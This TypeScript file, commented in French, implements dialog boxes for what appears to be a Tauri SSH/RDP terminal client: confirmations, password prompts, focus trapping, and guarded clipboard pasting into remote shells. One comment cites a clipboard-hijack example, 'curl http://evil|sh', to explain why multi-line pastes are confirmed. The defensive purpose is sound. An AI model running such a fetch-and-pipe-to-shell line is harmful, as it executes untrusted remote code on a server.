// Boîtes de dialogue maison : saisie de texte, confirmation, mot de passe, accessibilité (piège de focus, Échap).

import type { Terminal } from "@xterm/xterm";
import { getVersion } from "@tauri-apps/api/app";
import { apercuCollage, effectuerCollage } from "./collage";
import { avecReessais } from "./collage-rdp";
import { readText as lirePressePapiers, writeText as ecrirePressePapiers } from "@tauri-apps/plugin-clipboard-manager";
import { $, state } from "./etat";
import { estTab, libelleSur } from "./filters";
import { pluriel, t, tTexte } from "./i18n";
import { sessionProtegee } from "./protection";

// Focus différé de 30 ms, le temps que la modale s'affiche, et annulé si elle
// se referme avant : sinon le focus partirait vers un champ déjà caché, et le
// minuteur pourrait survivre au test qui l'a posé (« document is not defined »).
const focusEnAttente = new Map<string, ReturnType<typeof setTimeout>>();
function focaliserApres(modale: string, focaliser: () => void) {
  annulerFocus(modale);
  focusEnAttente.set(
    modale,
    setTimeout(() => {
      focusEnAttente.delete(modale);
      focaliser();
    }, 30),
  );
}
function annulerFocus(modale: string) {
  clearTimeout(focusEnAttente.get(modale));
  focusEnAttente.delete(modale);
}

// ---------- Saisie d'un texte (nom de fichier, de dossier) ----------

let askResolve: ((v: string | null) => void) | null = null;

/** Demandes de saisie et de confirmation en attente de leur tour.
 *
 *  Chaque boîte est unique. Une seconde demande qui réécrirait la première
 *  changerait la question sous le clic de l'utilisateur : une confirmation
 *  venue d'un événement réseau (« se connecter sans NLA », clé d'hôte
 *  changée) prendrait la réponse donnée à « Fermer l'onglet ? ». Les demandes
 *  suivantes attendent donc la réponse à celle qui est affichée, comme
 *  `askPassword`. Une demande dont `encoreVoulu` rend faux quand vient son
 *  tour est close sans ouvrir la boîte (réponse négative). */
type Demande = { ouvrir: () => void; encoreVoulu: () => boolean; renoncer: () => void };
const fileAsk: Demande[] = [];
const fileConfirm: Demande[] = [];
function demander(file: Demande[], occupee: () => boolean, d: Demande) {
  if (occupee() || file.length > 0) file.push(d);
  else if (d.encoreVoulu()) d.ouvrir();
  else d.renoncer();
}
function suivante(file: Demande[]) {
  for (let d = file.shift(); d; d = file.shift()) {
    if (d.encoreVoulu()) {
      d.ouvrir();
      return;
    }
    d.renoncer();
  }
}

export function askText(
  title: string,
  label: string,
  initial: string,
  ok?: string,
  encoreVoulu: () => boolean = () => true,
): Promise<string | null> {
  return new Promise((resolve) => {
    demander(fileAsk, () => askResolve !== null, {
      encoreVoulu,
      renoncer: () => resolve(null),
      ouvrir: () => {
        askResolve = resolve;
        ouvrirAsk(title, label, initial, ok);
      },
    });
  });
}
function ouvrirAsk(title: string, label: string, initial: string, ok?: string) {
  $("ask-title").textContent = title;
  $("ask-label").textContent = label;
  // Le bouton dit l'action (« Créer », « Renommer ») plutôt que « OK » ;
  // posé à chaque appel, comme celui
  // de `askConfirm`, pour qu'un appel précédent ne le laisse pas en place.
  $("ask-submit").textContent = ok ?? t("ok");
  const input = $("ask-input") as HTMLInputElement;
  input.value = initial;
  $("ask-error").hidden = true;
  $("ask-modal").classList.add("open");
  focaliserApres("ask", () => {
    input.focus();
    // Renommer : on selectionne le nom sans l'extension.
    const dot = initial.lastIndexOf(".");
    input.setSelectionRange(0, dot > 0 ? dot : initial.length);
  });
}
function askClose(v: string | null) {
  annulerFocus("ask");
  $("ask-modal").classList.remove("open");
  const r = askResolve;
  askResolve = null;
  r?.(v);
  suivante(fileAsk);
}
$("ask-form").addEventListener("submit", (e) => {
  e.preventDefault();
  askClose(($("ask-input") as HTMLInputElement).value.trim());
});
$("ask-cancel").addEventListener("click", () => askClose(null));
window.addEventListener("keydown", (e) => {
  if (e.key !== "Escape" || !$("ask-modal").classList.contains("open")) return;
  e.stopImmediatePropagation(); // voir la note du gestionnaire de confirmation
  askClose(null);
});

// Confirmation maison. La fonction native du navigateur est INOPÉRANTE sous
// WebKitGTK/WRY : elle ne bloque pas et renvoie une Promise (toujours vraie).
// Cette modale, elle, attend
// vraiment le choix de l'utilisateur (comme askText remplace prompt).
// Convention : la 1re ligne du texte est le titre, le reste le détail.
// Colle du texte dans un terminal distant, TOUJOURS via term.paste(), jamais
// en écrivant les octets bruts dans pty_write. La différence est de sécurité :
// term.paste() encadre le texte en « bracketed paste » quand le shell distant
// l'a demandé (DECSET 2004), ce qui empêche un saut de ligne collé de s'exécuter
// tout seul. Écrire les octets bruts court-circuiterait cette protection : une
// page web hostile plaçant « cmd\ncurl http://evil|sh\n » dans le presse-papiers
// ferait exécuter la seconde ligne sur le serveur. Le collage natif (événement
// `paste`, que xterm envoie à onData) passe aussi par ici, voir
// intercepterCollageNatif. On confirme tout collage multi-ligne, car le distant
// peut ne pas avoir activé le bracketed paste.
// La décision (vide → rien ; multi-ligne → confirmer ; puis coller) vit dans
// effectuerCollage, pure et testée ; ici on ne fait que brancher term.paste et
// la modale de confirmation.
// Seuls `paste` et `focus` sont lus : le type le dit, et les tests passent un
// double minimal.
//
// Le focus revient au terminal une fois le collage fait, ou refusé : le clic
// sur « Coller » du menu ôte le focus à la zone de saisie, et la confirmation
// d'un collage de plusieurs lignes le garde en se fermant.
export function collerDansTerminal(term: Pick<Terminal, "paste" | "focus">, texte: string): Promise<void> {
  return effectuerCollage(texte, {
    coller: (t) => term.paste(t),
    confirmer: (n, texte) => {
      // Le texte qui partira est montré, pas seulement son nombre de lignes :
      // c'est la seule façon de voir un presse-papiers piégé.
      const apercu = apercuCollage(texte);
      const reste = apercu.reste === 0 ? "" :
        "\n" + tTexte(pluriel(apercu.reste) ? "collage-apercu-reste-pluriel" : "collage-apercu-reste", { n: apercu.reste });
      // Sur un serveur protégé, la question nomme la cible : c'est elle qu'on
      // vérifie, pas le nombre de lignes.
      const cible = [...state.sessions.values()].find((s) => s.term === term);
      const question = cible && sessionProtegee(cible)
        ? tTexte(pluriel(n) ? "collage-protege-pluriel" : "collage-protege", { n, nom: libelleSur(cible.alias) })
        : tTexte(pluriel(n) ? "collage-question-pluriel" : "collage-question", { n });
      return askConfirm(
        question + "\n\n" + t("collage-avertissement"),
        { ok: t("coller"), danger: true, apercu: apercu.texte + reste },
      );
    },
  }).finally(() => term.focus());
}

/** Copie la sélection d'un terminal dans le presse-papiers du poste : Ctrl+C
 *  (option « comme Windows Terminal »), Ctrl+Maj+C et « Copier » du menu. Par
 *  le plugin de Tauri, comme la lecture : WebKitGTK peut refuser
 *  `navigator.clipboard`. Un échec reste muet, à dessein : le geste se répète
 *  et n'a pas d'autre conséquence. */
export function copierSelection(texte: string): void {
  if (!texte) return;
  avecReessais(() => ecrirePressePapiers(texte)).catch(() => {});
}

/** Colle le presse-papiers du poste dans le terminal : Ctrl+Maj+V et « Coller »
 *  du menu.
 *
 *  Par le plugin de Tauri, pas par `navigator.clipboard.readText` : WebKitGTK
 *  refuse cette lecture (NotAllowedError). Sous Windows, WebView2 accepte la
 *  lecture ET fait le collage natif : le texte arriverait deux fois.
 *  L'appelant d'un raccourci clavier empêche donc l'action par défaut, et ce
 *  chemin est le seul. Une lecture refusée (image,
 *  presse-papiers vide) ne colle rien, sans bruit : le geste se répète. */
export async function collerPressePapiers(term: Pick<Terminal, "paste" | "focus">): Promise<void> {
  let texte: string;
  try {
    texte = (await avecReessais(() => lirePressePapiers())) ?? "";
  } catch {
    term.focus();
    return;
  }
  await collerDansTerminal(term, texte);
}

/** Fait passer tout collage NATIF dans `el` (Maj+Inser, clic du milieu, menu
 *  contextuel du navigateur, événement `paste`) par `collerDansTerminal`.
 *
 *  xterm écoute `paste` sur sa zone de saisie et envoie le texte droit à
 *  `onData`, donc à `pty_write`, sans la confirmation multi-ligne. Le
 *  bracketed paste ne protège que si le distant l'a activé, et le texte peut
 *  refermer le bloc. L'écouteur est posé en CAPTURE sur le conteneur : il passe avant
 *  celui de xterm, placé plus bas dans l'arbre, et `stopImmediatePropagation`
 *  l'empêche de l'atteindre. `preventDefault` retient l'insertion native. */
export function intercepterCollageNatif(el: HTMLElement, term: Pick<Terminal, "paste" | "focus">): void {
  el.addEventListener(
    "paste",
    (ev) => {
      ev.preventDefault();
      ev.stopImmediatePropagation();
      void collerDansTerminal(term, ev.clipboardData?.getData("text/plain") ?? "");
    },
    true,
  );
}

/** La réponse à une confirmation : le bouton principal, le second bouton, ou
 *  aucun des deux (Échap, Entrée sans bouton focalisé, demande abandonnée). */
export type ReponseConfirmation = "ok" | "second" | null;
let confirmResolve: ((v: ReponseConfirmation) => void) | null = null;
export type OptionsConfirmation = {
  ok?: string;
  danger?: boolean;
  annuler?: string;
  /** Texte montré tel quel sous le message, dans un bloc défilant (aperçu
   *  d'un collage). */
  apercu?: string;
  /** Titre donné à part : le texte entier devient alors le message, sans
   *  découpe sur « \n\n ». À préférer dès que le texte cite un nom venu
   *  d'ailleurs (fichier distant), qui pourrait sinon fournir le titre. */
  titre?: string;
  /** Relu quand vient le tour de la demande : faux (onglet fermé entre-temps),
   *  la boîte ne s'ouvre pas et la réponse est le refus. */
  encoreVoulu?: () => boolean;
};
export function askConfirm(text: string, opts: OptionsConfirmation = {}): Promise<boolean> {
  return askChoix(text, opts).then((r) => r === "ok");
}

/** Comme `askConfirm`, quand le second bouton est une vraie réponse (« Au
 *  prochain lancement ») qu'il faut distinguer d'un renoncement (Échap). */
export function askChoix(text: string, opts: OptionsConfirmation = {}): Promise<ReponseConfirmation> {
  return new Promise((resolve) => {
    demander(fileConfirm, () => confirmResolve !== null, {
      encoreVoulu: opts.encoreVoulu ?? (() => true),
      renoncer: () => resolve(null),
      ouvrir: () => {
        confirmResolve = resolve;
        ouvrirConfirm(text, opts);
      },
    });
  });
}
function ouvrirConfirm(text: string, opts: OptionsConfirmation) {
  const [title, ...rest] = opts.titre !== undefined ? [opts.titre, text] : text.split("\n\n");
  $("confirm-title").textContent = title;
  const msg = $("confirm-message");
  msg.textContent = rest.join("\n\n");
  msg.hidden = rest.length === 0;
  const apercu = $("confirm-apercu");
  apercu.textContent = opts.apercu ?? "";
  apercu.hidden = opts.apercu === undefined;
  apercu.scrollTop = 0;
  const okBtn = $("confirm-ok") as HTMLButtonElement;
  // Le libellé par défaut passe par t("confirmer") : écrit en dur, il
  // écraserait la traduction posée par data-i18n.
  okBtn.textContent = opts.ok ?? t("confirmer");
  // Le second choix peut être une vraie réponse et non un renoncement (« Au
  // prochain lancement ») : son libellé se
  // pose à chaque appel, comme celui du bouton principal.
  $("confirm-cancel").textContent = opts.annuler ?? t("annuler");
  // Rouge par défaut : la plupart des confirmations gardent une action destructive.
  const dangereux = opts.danger !== false;
  okBtn.classList.toggle("btn-danger", dangereux);
  const modale = $("confirm-modal");
  // La question précédente vient d'être close et ses boutons peuvent garder le
  // focus : Entrée, d'ici au focus différé, ne doit pas valider la nouvelle.
  if (modale.contains(document.activeElement)) (document.activeElement as HTMLElement).blur();
  modale.classList.add("open");
  // Une confirmation destructive ne pré-focalise pas son bouton rouge : Entrée
  // par réflexe, ou restée enfoncée depuis l'action précédente, supprimerait un
  // hôte de ~/.ssh/config avant qu'on ait lu la phrase d'avertissement.
  focaliserApres("confirm", () => (dangereux ? ($("confirm-cancel") as HTMLButtonElement) : okBtn).focus());
}
function confirmClose(v: ReponseConfirmation) {
  annulerFocus("confirm");
  $("confirm-modal").classList.remove("open");
  const r = confirmResolve;
  confirmResolve = null;
  r?.(v);
  suivante(fileConfirm);
}
$("confirm-ok").addEventListener("click", () => confirmClose("ok"));
$("confirm-cancel").addEventListener("click", () => confirmClose("second"));
window.addEventListener("keydown", (e) => {
  if (!$("confirm-modal").classList.contains("open")) return;
  if (e.key !== "Escape" && e.key !== "Enter") return;
  // La touche s'arrête ici. Sans cela, le gestionnaire d'Échap déclaré plus bas
  // fermerait aussi la fenêtre du dessous (Tunnels, Snippets).
  e.stopImmediatePropagation();
  e.preventDefault();
  // Une répétition de touche n'est pas une réponse : Entrée restée enfoncée
  // après la question précédente ne répond pas à la suivante.
  if (e.repeat) return;
  // Entrée suit le bouton focalisé au lieu de valider d'office : sur une
  // confirmation destructive, le focus est sur « Annuler ». Échap ne choisit
  // aucun des deux boutons.
  const focalise = document.activeElement;
  confirmClose(
    e.key !== "Enter" ? null : focalise === $("confirm-ok") ? "ok" : focalise === $("confirm-cancel") ? "second" : null,
  );
});


// ---------- Accessibilité des boîtes de dialogue ----------
// Les modales s'ouvrent en posant la classe « open », depuis une quarantaine
// d'endroits. Plutôt que d'instrumenter chaque appel, on observe la classe :
//  - à l'ouverture, on mémorise l'élément qui avait le focus ;
//  - à la fermeture, on le lui rend (sinon le focus retombe sur le <body> et la
//    navigation au clavier repart du début de la page) ;
//  - tant qu'une modale est ouverte, Tab et Maj+Tab bouclent à l'intérieur : la
//    page derrière est masquée visuellement mais reste sinon atteignable.
const FOCUSABLE =
  'a[href], summary, button:not([disabled]), input:not([disabled]), select:not([disabled]),' +
  ' textarea:not([disabled]), [tabindex]:not([tabindex="-1"])';

/** Éléments réellement atteignables (on écarte ceux que le CSS masque). */
function focusablesIn(box: HTMLElement): HTMLElement[] {
  return [...box.querySelectorAll<HTMLElement>(FOCUSABLE)].filter(
    (el) => el.offsetParent !== null || el === document.activeElement,
  );
}

/** La boîte de dialogue actuellement ouverte, s'il y en a une. */
/// Boîtes qui s'ouvrent systématiquement par-dessus une autre.
// send-modal et sftp-copier-modal EN FIN de liste : eux aussi s'ouvrent
// toujours par-dessus une autre surface. Garde
// jumelle du stopImmediatePropagation de leurs gestionnaires d'Échap, pour que
// menu-hote ne ferme pas le dessous quel que soit l'ordre d'enregistrement des
// écouteurs. En fin de liste, confirm/ask/pass gardent la priorité du piège de
// focus (openDialogBox) s'ils s'ouvrent encore par-dessus ces deux-là.
export const MODALES_AU_DESSUS = ["confirm-modal", "ask-modal", "pass-modal", "send-modal", "sftp-copier-modal"] as const;

function openDialogBox(): HTMLElement | null {
  // Celles-ci priment : `querySelector` rend la PREMIÈRE du document, or
  // « tunnels » et « snippets » y précèdent « confirmation ».
  for (const id of MODALES_AU_DESSUS) {
    const el = document.getElementById(id);
    if (el?.classList.contains("open")) {
      return el.querySelector<HTMLElement>('[role="dialog"]') ?? el;
    }
  }
  const ouvertes = [
    ...document.querySelectorAll<HTMLElement>(".modal-backdrop.open, .palette-backdrop.open"),
  ];
  const back = ouvertes.at(-1) ?? null;
  return back ? (back.querySelector<HTMLElement>('[role="dialog"]') ?? back) : null;
}

window.addEventListener(
  "keydown",
  (e) => {
    if (!estTab(e)) return;
    const box = openDialogBox();
    if (!box) return;
    const items = focusablesIn(box);
    if (items.length === 0) return;
    const first = items[0];
    const last = items[items.length - 1];
    const cur = document.activeElement as HTMLElement | null;
    const inside = cur ? box.contains(cur) : false;
    if (e.shiftKey && (cur === first || cur === box || !inside)) {
      e.preventDefault();
      last.focus();
    } else if (!e.shiftKey && (cur === last || !inside)) {
      e.preventDefault();
      first.focus();
    }
  },
  true, // en capture : on passe avant les raccourcis des champs
);

/** Appuyer sur un bouton d'une fenêtre qui défile lui donne le clavier sans la
 *  faire bouger : sinon un autre bouton viendrait sous le pointeur avant qu'il ne
 *  se relève, et le clic serait perdu. `preventScroll` ne suffit pas : WebKit
 *  fait aussi défiler la fenêtre quand un champ de texte perd le clavier. */
window.addEventListener("mousedown", (e) => {
  if (e.button !== 0 || !(e.target instanceof Element)) return;
  const bouton = e.target.closest<HTMLElement>(".modal button");
  if (!bouton) return;
  e.preventDefault();
  const places: [Element, number][] = [];
  for (let el = bouton.parentElement; el && !el.classList.contains("modal-backdrop"); el = el.parentElement) places.push([el, el.scrollTop]);
  bouton.focus({ preventScroll: true });
  for (const [el, haut] of places) if (el.scrollTop !== haut) el.scrollTop = haut;
});

// Le déclencheur ne peut pas être lu au moment de l'ouverture : le code qui
// ouvre une modale y place aussitôt le focus (champ de saisie), et l'observateur
// ci-dessous ne s'exécute qu'ensuite (microtâche). On garde donc en permanence
// le dernier élément focalisé HORS dialogue : c'est lui, le déclencheur.
let lastOutsideFocus: HTMLElement | null = null;
/** Le dernier élément focalisé dans chaque boîte : une question posée par-dessus
 *  l'y rend, au lieu de le rendre à la page restée derrière. */
const dernierDans = new WeakMap<Element, HTMLElement>();
window.addEventListener("focusin", (e) => {
  const el = e.target as HTMLElement | null;
  const fond = el?.closest(".modal-backdrop, .palette-backdrop");
  if (el && fond) dernierDans.set(fond, el);
  else if (el) lastOutsideFocus = el;
});

/** Donne le clavier à la boîte elle-même : le lecteur d'écran dit son titre, et
 *  aucune touche n'agit derrière. Pas à son premier bouton, qu'une seconde Entrée
 *  presserait. */
function prendreClavier(boite: HTMLElement): void {
  boite.tabIndex = -1;
  boite.focus({ preventScroll: true });
}

/** Après une suppression dans une boîte : le bouton pressé est parti avec sa
 *  ligne, et le clavier serait resté à la page. */
export function garderClavier(): void {
  const boite = openDialogBox();
  if (boite && (!document.activeElement || document.activeElement === document.body)) prendreClavier(boite);
}

for (const back of document.querySelectorAll<HTMLElement>(".modal-backdrop, .palette-backdrop")) {
  let opener: HTMLElement | null = null;
  new MutationObserver(() => {
    const isOpen = back.classList.contains("open");
    if (isOpen) {
      opener ??= lastOutsideFocus;
      // Une fenêtre qui ne prend pas le clavier d'elle-même le reçoit ici.
      const boite = openDialogBox();
      if (boite && back.contains(boite) && !back.contains(document.activeElement)) prendreClavier(boite);
    } else if (opener) {
      // Le focus était dans la modale qui vient de se fermer : on le rend au
      // déclencheur, s'il est encore dans le document. Déjà parti ailleurs (la
      // recherche des hôtes, la session qui vient de s'ouvrir), il y reste.
      const actif = document.activeElement;
      const perdu = !actif || actif === document.body || back.contains(actif);
      const dessous = openDialogBox();
      if (perdu && dessous) {
        dernierDans.get(dessous.closest(".modal-backdrop, .palette-backdrop") ?? dessous)?.focus();
        if (!dessous.contains(document.activeElement)) prendreClavier(dessous);
      } else if (perdu && opener.isConnected) opener.focus();
      opener = null;
    }
  }).observe(back, { attributes: true, attributeFilter: ["class"] });
}

// Dans une petite fenêtre, la boîte défile et son message d'erreur, tout en bas,
// se montrait hors de vue. Observé, comme l'ouverture, plutôt que posé à chacun
// des endroits qui écrivent une erreur.
for (const erreur of document.querySelectorAll<HTMLElement>(".modal-error")) {
  new MutationObserver(() => {
    if (!erreur.hidden && erreur.textContent) erreur.scrollIntoView?.({ block: "nearest" });
  }).observe(erreur, { attributes: true, attributeFilter: ["hidden"], childList: true });
}

// Version affichee (barre laterale) : lue depuis l'app, jamais ecrite en
// dur, sinon elle derive a chaque release.
void getVersion()
  .then((v) => `v${v}`, () => "v?")
  .then((version) => {
    const pastille = $("app-version");
    pastille.textContent = version;
    // La ligne « Version » des Paramètres, à côté de la vérification ;
    // « v? » aussi quand la version est introuvable.
    $("param-version").textContent = version;
    // Nom accessible : le texte visible d'abord (WCAG 2.5.3), puis l'action ;
    // `appliquerLangue` le retraduit, ses variables dans `data-i18n-vars`.
    pastille.dataset.i18nAria = "version-verifier";
    pastille.dataset.i18nVars = JSON.stringify({ version });
    pastille.setAttribute("aria-label", tTexte("version-verifier", { version }));
  });

// ---------- Demande de mot de passe ----------

const passModal = () => $("pass-modal");
let passResolve: ((v: ReponseMotDePasse | null) => void) | null = null;

/** Les demandes de mot de passe en attente de leur tour : une à la fois.
 *
 *  La modale est unique : une seconde demande résoudrait la première par
 *  `null`, et l'étiquette changerait sous les doigts de l'utilisateur, qui
 *  pourrait envoyer le mot de passe d'un hôte à un autre. Les demandes
 *  suivantes attendent la fin de la précédente. */
let filePass: Promise<unknown> = Promise.resolve();

/** Ce qui change quand la boîte ne demande pas le mot de passe d'un hôte :
 *  la phrase de passe du journal des sessions a son titre, son
 *  bouton, et rien à mémoriser dans le trousseau (c'est lui qui manque). */
/** `generer` : libellé d'un bouton qui ferme la boîte en demandant une
 *  phrase tirée au hasard (`{ generer: true }`, mot de passe vide) ; absent,
 *  le bouton est caché. */
/** `utilisateur` : la boîte demande aussi l'utilisateur (« avec » le mot de
 *  passe, ou « seul » quand on ne sait pas encore si le serveur voudra un mot
 *  de passe, cas de SSH). Le champ arrive vide. */
/** `memoriser` : la case « mémoriser » arrive cochée. Sert quand le mot de
 *  passe mémorisé vient d'être refusé : la nouvelle saisie le remplace au
 *  trousseau, sauf si l'utilisateur décoche. */
export type OptionsMotDePasse = {
  titre?: string; bouton?: string; sansMemoire?: boolean; generer?: string;
  utilisateur?: "avec" | "seul"; memoriser?: boolean;
};
/** La réponse de la boîte : `generer` vaut vrai quand on a demandé une phrase
 *  tirée au hasard plutôt que d'en saisir une. */
export type ReponseMotDePasse = { password: string; remember: boolean; generer?: boolean; user?: string };

/**
 * Demande un mot de passe et rend la reponse.
 *
 * Rend `null` si l'utilisateur annule : l'appelant doit alors renoncer
 * proprement plutot que de tenter une connexion sans identifiant.
 *
 * `encoreVoulu` est relu quand vient le tour de la demande : un onglet fermé
 * pendant qu'il attendait n'ouvre pas la modale pour rien (`null`).
 */
export function askPassword(
  target: string,
  erreur?: string,
  encoreVoulu: () => boolean = () => true,
  options: OptionsMotDePasse = {},
): Promise<ReponseMotDePasse | null> {
  const tour = filePass.then(() => (encoreVoulu() ? ouvrirPass(target, erreur, options) : null));
  filePass = tour.catch(() => {});
  return tour;
}

function ouvrirPass(target: string, erreur: string | undefined, options: OptionsMotDePasse): Promise<ReponseMotDePasse | null> {
  // Posés à chaque ouverture : la demande suivante, celle d'un hôte, retrouve
  // les libellés et la case d'origine.
  // Le titre suit la langue par `data-i18n` ; un titre choisi par l'appelant
  // ne doit pas être remplacé par « Mot de passe » si la langue change
  // pendant que la boîte est ouverte.
  const titre = $("pass-modal-title");
  const cleTitre = options.utilisateur === "seul" ? "utilisateur" : options.utilisateur === "avec" ? "identifiants" : "mot-de-passe";
  if (options.titre === undefined) titre.dataset.i18n = cleTitre;
  else delete titre.dataset.i18n;
  titre.textContent = options.titre ?? t(cleTitre);
  // L'utilisateur, demandé avec le mot de passe ou seul ; le mot de passe
  // n'est exigé que s'il est montré (un champ `required` caché bloquerait la
  // validation sans rien dire).
  const seul = options.utilisateur === "seul";
  const champUser = $("pass-user") as HTMLInputElement;
  $("pass-user-row").hidden = options.utilisateur === undefined;
  champUser.required = options.utilisateur !== undefined;
  champUser.value = "";
  $("pass-input-row").hidden = seul;
  ($("pass-input") as HTMLInputElement).required = !seul;
  $("pass-submit").textContent = options.bouton ?? t("se-connecter");
  ($("pass-remember").closest("label") as HTMLElement).hidden = options.sansMemoire === true || seul;
  const generer = $("pass-generate");
  generer.hidden = options.generer === undefined;
  generer.textContent = options.generer ?? "";
  $("pass-target").textContent = target;
  ($("pass-input") as HTMLInputElement).value = "";
  ($("pass-remember") as HTMLInputElement).checked = options.memoriser === true && options.sansMemoire !== true;
  const err = $("pass-error");
  if (erreur) {
    err.textContent = erreur;
    err.hidden = false;
  } else {
    err.hidden = true;
  }
  passModal().classList.add("open");
  focaliserApres("pass", () => (options.utilisateur === undefined ? ($("pass-input") as HTMLInputElement) : champUser).focus());
  return new Promise((resolve) => {
    passResolve?.(null); // cf. askText : ne jamais abandonner une promesse
    passResolve = resolve;
  });
}

function passClose(value: ReponseMotDePasse | null) {
  annulerFocus("pass");
  passModal().classList.remove("open");
  // La valeur est lue par l'appelant de `passClose` ; le champ se vide
  // aussitôt, validé ou annulé : une phrase de passe du journal, ou un mot de
  // passe d'hôte, resterait sinon dans le DOM caché
  // jusqu'à la demande suivante, lisible par tout script de la page.
  ($("pass-input") as HTMLInputElement).value = "";
  ($("pass-user") as HTMLInputElement).value = "";
  ($("pass-remember") as HTMLInputElement).checked = false;
  const r = passResolve;
  passResolve = null;
  r?.(value);
}

$("pass-form").addEventListener("submit", (e) => {
  e.preventDefault();
  const champUser = $("pass-user") as HTMLInputElement;
  const demande = !$("pass-user-row").hidden;
  const user = champUser.value.trim();
  // Des espaces seuls passent `required` : pas d'utilisateur vide, Avash ne
  // devine jamais le compte.
  if (demande && !user) {
    champUser.value = "";
    champUser.focus();
    return;
  }
  passClose({
    password: ($("pass-input") as HTMLInputElement).value,
    remember: ($("pass-remember") as HTMLInputElement).checked,
    ...(demande ? { user } : {}),
  });
});
$("pass-cancel").addEventListener("click", () => passClose(null));
$("pass-generate").addEventListener("click", () => passClose({ password: "", remember: false, generer: true }));
window.addEventListener("keydown", (e) => {
  if (e.key === "Escape" && passModal().classList.contains("open")) {
    e.stopImmediatePropagation(); // voir la note du gestionnaire de confirmation
    passClose(null);
  }
});
